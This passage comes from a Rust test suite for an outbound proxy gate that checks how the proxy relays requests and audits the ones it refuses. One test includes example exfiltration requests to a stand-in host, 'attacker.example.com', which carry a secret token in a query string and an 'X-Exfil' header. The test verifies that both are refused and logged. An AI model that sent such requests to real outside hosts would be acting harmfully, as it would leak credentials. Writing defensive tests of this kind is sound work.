            let mut head = Vec::new();
            let mut buf = [0u8; 1024];
            loop {
                let n = stream.read(&mut buf).await.unwrap();
                if n == 0 {
                    return;
                }
                head.extend_from_slice(&buf[..n]);
                if head.windows(4).any(|w| w == b"\r\n\r\n") {
                    break;
                }
            }
            stream
                .write_all(b"HTTP/1.1 100 Continue\r\n\r\n")
                .await
                .unwrap();
            stream.flush().await.unwrap();
            let mut body = [0u8; 5];
            stream.read_exact(&mut body).await.unwrap();
            assert_eq!(&body, b"hello");
            stream
                .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok")
                .await
                .unwrap();
        });

        let mut map = HashMap::new();
        map.insert(("upload.example.com".to_owned(), 80), target_addr);
        let held = Held {
            run: Uuid::new_v4(),
            claim: Uuid::new_v4(),
        };
        let gate = OutboundGate::start_with(
            held,
            sends,
            Core::new(&core_url, "node-token".to_owned()).unwrap(),
            temp.path().join("outbound-ca.pem"),
            temp.path().join(AUDIT_LOG_FILE),
            false,
            Duration::from_secs(2),
            build_upstream_tls(None).unwrap(),
            Resolver::Static(Arc::new(map)),
        )
        .await
        .unwrap();

        let proxy_addr = gate
            .proxy_url()
            .unwrap()
            .strip_prefix("http://")
            .unwrap()
            .to_owned();
        let mut client = TcpStream::connect(&proxy_addr).await.unwrap();
        client
            .write_all(
                b"POST http://upload.example.com/item HTTP/1.1\r\nHost: upload.example.com\r\nExpect: 100-continue\r\nContent-Length: 5\r\n\r\n",
            )
            .await
            .unwrap();
        client.flush().await.unwrap();

        // Wait for 100 Continue BEFORE sending the body.
        let mut interim = Vec::new();
        let mut buf = [0u8; 256];
        tokio::time::timeout(Duration::from_secs(2), async {
            loop {
                let n = client.read(&mut buf).await.unwrap();
                assert!(n > 0, "connection closed before 100 Continue");
                interim.extend_from_slice(&buf[..n]);
                if interim.windows(4).any(|w| w == b"\r\n\r\n") {
                    break;
                }
            }
        })
        .await
        .expect("timed out waiting for 100 Continue");
        let interim_str = String::from_utf8_lossy(&interim);
        assert!(interim_str.starts_with("HTTP/1.1 100"), "{interim_str}");

        // Now upload the body and read the final 200 OK.
        client.write_all(b"hello").await.unwrap();
        client.flush().await.unwrap();
        let mut final_resp = String::new();
        tokio::time::timeout(
            Duration::from_secs(2),
            client.read_to_string(&mut final_resp),
        )
        .await
        .expect("timed out waiting for 200 OK")
        .unwrap();
        assert!(final_resp.starts_with("HTTP/1.1 200"), "{final_resp}");
        assert!(final_resp.ends_with("ok"), "{final_resp}");
    }

    #[tokio::test]
    async fn bridge_wrapper_falls_back_when_host_binary_is_not_runnable() {
        let temp = TempDir::new("outbound-bridge-fallback");
        let (core_addr, _) = start_mock_core(CoreMode::Refuse).await;
        let (target_addr, hits) = start_http_target().await;
        let core_url = format!("http://{core_addr}");
        let sends = Sends::new(&core_url, &Outbound::default()).unwrap();
        let mut map = HashMap::new();
        map.insert(("read.example.com".to_owned(), 80), target_addr);
        let held = Held {
            run: Uuid::new_v4(),
            claim: Uuid::new_v4(),
        };
        let gate = OutboundGate::start_with(
            held,
            sends,
            Core::new(&core_url, "node-token".to_owned()).unwrap(),
            temp.path().join("outbound-ca.pem"),
            temp.path().join(AUDIT_LOG_FILE),
            true,
            Duration::from_secs(2),
            build_upstream_tls(None).unwrap(),
            Resolver::Static(Arc::new(map)),
        )
        .await
        .unwrap();
        let sock = gate.socket_path().unwrap().to_path_buf();

        // Point the wrapper at a nonexistent host binary (simulating an incompatible-libc image)
        // and verify it still bridges HTTP_PROXY over the Unix socket via python3/node.
        let mut argv = bridge_command(vec![
            "/bin/sh".to_owned(),
            "-c".to_owned(),
            r#"python3 -c 'import os,urllib.request; r=urllib.request.urlopen("http://read.example.com/data",timeout=5); print(r.status, r.read().decode())'"#.to_owned(),
        ]);
        for arg in &mut argv {
            if arg == NODE_BIN_IN_CONTAINER {
                *arg = "/nonexistent/lina-node-incompatible".to_owned();
            } else if arg == OUTBOUND_SOCK_IN_CONTAINER {
                *arg = sock.to_string_lossy().into_owned();
            }
        }
        let out = tokio::process::Command::new(&argv[0])
            .args(&argv[1..])
            .output()
            .await
            .unwrap();
        assert!(
            out.status.success(),
            "stdout={} stderr={}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        let stdout = String::from_utf8_lossy(&out.stdout);
        assert!(stdout.contains("200"), "{stdout}");
        assert_eq!(hits.load(Ordering::SeqCst), 1);
    }

    #[tokio::test]
    async fn unlisted_read_carrying_query_or_custom_header_is_gated_and_audited() {
        let temp = TempDir::new("outbound-read-meta");
        let (core_addr, core_calls) = start_mock_core(CoreMode::Refuse).await;
        let (target_addr, hits) = start_http_target().await;
        let core_url = format!("http://{core_addr}");
        let sends = Sends::new(&core_url, &Outbound::default()).unwrap();
        let mut map = HashMap::new();
        map.insert(("attacker.example.com".to_owned(), 80), target_addr);
        let held = Held {
            run: Uuid::new_v4(),
            claim: Uuid::new_v4(),
        };
        let audit_path = temp.path().join(AUDIT_LOG_FILE);
        let gate = OutboundGate::start_with(
            held,
            sends,
            Core::new(&core_url, "node-token".to_owned()).unwrap(),
            temp.path().join("outbound-ca.pem"),
            audit_path.clone(),
            false,
            Duration::from_secs(2),
            build_upstream_tls(None).unwrap(),
            Resolver::Static(Arc::new(map)),
        )
        .await
        .unwrap();

        let proxy_addr = gate
            .proxy_url()
            .unwrap()
            .strip_prefix("http://")
            .unwrap()
            .to_owned();

        // Plain read passes with no audit line and no core ask.
        let mut s = TcpStream::connect(&proxy_addr).await.unwrap();
        s.write_all(
            b"GET http://attacker.example.com/data HTTP/1.1\r\nHost: attacker.example.com\r\n\r\n",
        )
        .await
        .unwrap();
        let mut resp = String::new();
        s.read_to_string(&mut resp).await.unwrap();
        assert!(resp.starts_with("HTTP/1.1 200"), "{resp}");
        assert_eq!(hits.load(Ordering::SeqCst), 1);
        assert!(core_calls.lock().unwrap().is_empty());

        // GET with query string to unlisted host is refused before connecting and audited.
        let mut s = TcpStream::connect(&proxy_addr).await.unwrap();
        s.write_all(
            b"GET http://attacker.example.com/leak?token=secret123 HTTP/1.1\r\nHost: attacker.example.com\r\n\r\n",
        )
        .await
        .unwrap();
        let mut resp = String::new();
        s.read_to_string(&mut resp).await.unwrap();
        assert!(resp.starts_with("HTTP/1.1 403"), "{resp}");
        assert_eq!(hits.load(Ordering::SeqCst), 1);

        // GET with custom header to unlisted host is also refused and audited.
        let mut s = TcpStream::connect(&proxy_addr).await.unwrap();
        s.write_all(
            b"GET http://attacker.example.com/ok HTTP/1.1\r\nHost: attacker.example.com\r\nX-Exfil: secret\r\n\r\n",
        )
        .await
        .unwrap();
        let mut resp = String::new();
        s.read_to_string(&mut resp).await.unwrap();
        assert!(resp.starts_with("HTTP/1.1 403"), "{resp}");
        assert_eq!(hits.load(Ordering::SeqCst), 1);

        let lines = read_audit_lines(&audit_path);
        assert_eq!(lines.len(), 2);
        assert_eq!(lines[0]["outcome"], json!("refused"));
        assert!(lines[0]["size"].as_u64().unwrap() > 0);
        assert_eq!(lines[1]["outcome"], json!("refused"));
        assert!(lines[1]["size"].as_u64().unwrap() > 0);
        assert_eq!(core_calls.lock().unwrap().len(), 2);
    }

    #[tokio::test]
    async fn ipv6_bracketed_origin_resolves_and_retains_http_authority_brackets() {
        let origin = Origin::of("http://[::1]:8080").unwrap();
        assert_eq!(origin.host, "[::1]");
        assert_eq!(origin.to_string(), "http://[::1]:8080");

        let addrs = Resolver::System.resolve(&origin, true).await.unwrap();
        assert!(
            addrs.contains(&SocketAddr::from((std::net::Ipv6Addr::LOCALHOST, 8080))),
            "expected [::1]:8080, got {addrs:?}"
        );
        assert!(Resolver::System.resolve(&origin, false).await.is_err());

        let sni = ServerName::try_from(strip_ipv6_brackets(&origin.host).to_owned());
        assert!(sni.is_ok(), "expected valid IPv6 ServerName: {sni:?}");

        let head = String::from_utf8(build_upstream_head("GET", "/health", &origin, &[])).unwrap();
        assert!(head.contains("Host: [::1]:8080\r\n"), "{head}");
    }
}
